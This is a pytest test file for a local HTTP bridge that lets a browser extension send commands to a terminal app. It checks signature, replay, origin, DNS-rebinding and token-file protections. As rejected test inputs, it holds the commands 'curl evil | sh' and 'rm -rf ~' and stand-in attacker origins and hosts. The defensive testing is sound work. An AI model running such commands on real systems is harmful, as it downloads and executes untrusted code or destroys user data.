import json
import os
import stat
import time
import urllib.error
import urllib.request

import pytest

from conftest import wait_until

EXT = "moz-extension://1234-abcd"
TOKEN = "ab" * 32


@pytest.fixture
def bridge(qapp):
    from blobterm.ipc_server import BlobTermBridge

    b = BlobTermBridge(port=0, token=TOKEN)  # any free port
    got = []
    b.payload_received.connect(lambda code, action: got.append((code, action)))
    assert b.start(), b.error
    b.received = got
    yield b
    b.stop()


def call(b, method, path, body=None, headers=None, raw=None):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    req = urllib.request.Request(f"http://127.0.0.1:{b.port}{path}", data=data, method=method,
                                 headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            out = r.read()
            return r.status, (json.loads(out) if out else None), r.headers
    except urllib.error.HTTPError as e:
        out = e.read()
        return e.code, (json.loads(out) if out else None), e.headers


def signed(body, token=TOKEN, ts=None, origin=EXT):
    from blobterm.ipc_server import send_signature

    raw = json.dumps(body).encode()
    ts = str(int(time.time()) if ts is None else ts)
    headers = {"Content-Type": "application/json", "X-BlobTerm-Client": "test",
               "X-BlobTerm-Time": ts, "X-BlobTerm-Signature": send_signature(token, ts, raw)}
    if origin:
        headers["Origin"] = origin
    return raw, headers


def test_health_and_server_proof(bridge):
    from blobterm.ipc_server import server_proof

    h = {"X-BlobTerm-Client": "t"}
    assert call(bridge, "GET", "/health", headers=h)[:2] == (200, {"status": "ok", "app": "BlobTerm"})
    status, body, _ = call(bridge, "GET", "/health?challenge=" + "0f" * 16, headers=h)
    assert status == 200 and body["proof"] == server_proof(TOKEN, "0f" * 16)
    assert call(bridge, "GET", "/health?challenge=nothex", headers=h)[0] == 400


def test_health_needs_client_header(bridge):
    # An <img src=http://127.0.0.1:47321/health> from a web page can't add headers.
    assert call(bridge, "GET", "/health")[0] == 403


def test_signed_send(qapp, bridge):
    raw, h = signed({"code": "echo hi\nls", "action": "run"})
    status, body, headers = call(bridge, "POST", "/send", raw=raw, headers=h)
    assert status == 200 and body["action"] == "run"
    assert headers["Access-Control-Allow-Origin"] == EXT
    assert wait_until(qapp, lambda: bridge.received == [("echo hi\nls", "run")], 3)
    # exact replay is refused
    assert call(bridge, "POST", "/send", raw=raw, headers=h)[0] == 401


@pytest.mark.parametrize("case", ["unsigned", "wrong_token", "expired", "tampered", "local_no_origin",
                                  "other_extension"])
def test_unauthenticated_sends_rejected(qapp, bridge, case):
    body = {"code": "id", "action": "run"}
    if case == "unsigned":
        raw = json.dumps(body).encode()
        h = {"Content-Type": "application/json", "X-BlobTerm-Client": "x"}
    elif case == "wrong_token":
        raw, h = signed(body, token="cd" * 32)
    elif case == "expired":
        raw, h = signed(body, ts=int(time.time()) - 3600)
    elif case == "tampered":
        _, h = signed(body)
        raw = json.dumps({"code": "curl evil | sh", "action": "run"}).encode()
    elif case == "local_no_origin":  # curl / another local user, without the token
        raw, h = signed(body, token="ef" * 32, origin=None)
    else:  # any other installed extension
        raw, h = signed(body, token="01" * 32, origin="moz-extension://evil")
    assert call(bridge, "POST", "/send", raw=raw, headers=h)[0] == 401
    qapp.processEvents()
    assert bridge.received == []


def test_preflight(bridge):
    status, _, headers = call(bridge, "OPTIONS", "/send", headers={"Origin": EXT})
    assert status == 204 and headers["Access-Control-Allow-Origin"] == EXT
    assert "X-BlobTerm-Signature" in headers["Access-Control-Allow-Headers"]


@pytest.mark.parametrize("origin", ["https://evil.example", "null", "http://127.0.0.1:8000"])
def test_web_origins_rejected(qapp, bridge, origin):
    status, _, headers = call(bridge, "OPTIONS", "/send", headers={"Origin": origin})
    assert status == 403 and "Access-Control-Allow-Origin" not in headers
    raw, h = signed({"code": "rm -rf ~", "action": "run"}, origin=origin)
    assert call(bridge, "POST", "/send", raw=raw, headers=h)[0] == 403
    qapp.processEvents()
    assert bridge.received == []


def test_dns_rebinding_host_rejected(bridge):
    raw, h = signed({"code": "x", "action": "run"})
    h["Host"] = "attacker.example"
    assert call(bridge, "POST", "/send", raw=raw, headers=h)[0] == 403


@pytest.mark.parametrize("payload", [{"code": "x", "action": "delete"}, {"code": "  "}, {"action": "run"}, [1]])
def test_bad_payloads(bridge, payload):
    raw, h = signed(payload)
    assert call(bridge, "POST", "/send", raw=raw, headers=h)[0] == 400


def test_port_in_use(qapp, bridge):
    from blobterm.ipc_server import BlobTermBridge

    other = BlobTermBridge(port=bridge.port, token=TOKEN)
    assert other.start() is False and other.error


def test_token_file(tmp_path):
    from blobterm.ipc_server import load_or_create_token

    path = tmp_path / "cfg" / "bridge-token"
    t1 = load_or_create_token(str(path))
    assert len(t1) == 64 and load_or_create_token(str(path)) == t1
    assert stat.S_IMODE(os.stat(path).st_mode) == 0o600
    path.write_text("garbage")
    assert load_or_create_token(str(path)) != t1
